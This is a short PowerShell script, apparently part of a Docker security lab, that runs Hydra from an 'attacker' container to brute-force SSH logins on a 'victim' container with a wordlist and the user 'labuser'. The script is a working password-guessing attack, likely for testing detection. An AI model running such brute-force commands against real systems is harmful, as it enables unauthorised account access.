Write-Host "Running SSH brute force from attacker to victim..." -ForegroundColor Yellow

$cmd = @'
hydra -L /dev/null -P /opt/wordlists.txt -t 4 -f ssh://victim -s 22 -l labuser
'@

docker exec attacker bash -lc $cmd

Write-Host "Brute force complete (expected many failures and potentially one success)." -ForegroundColor Green


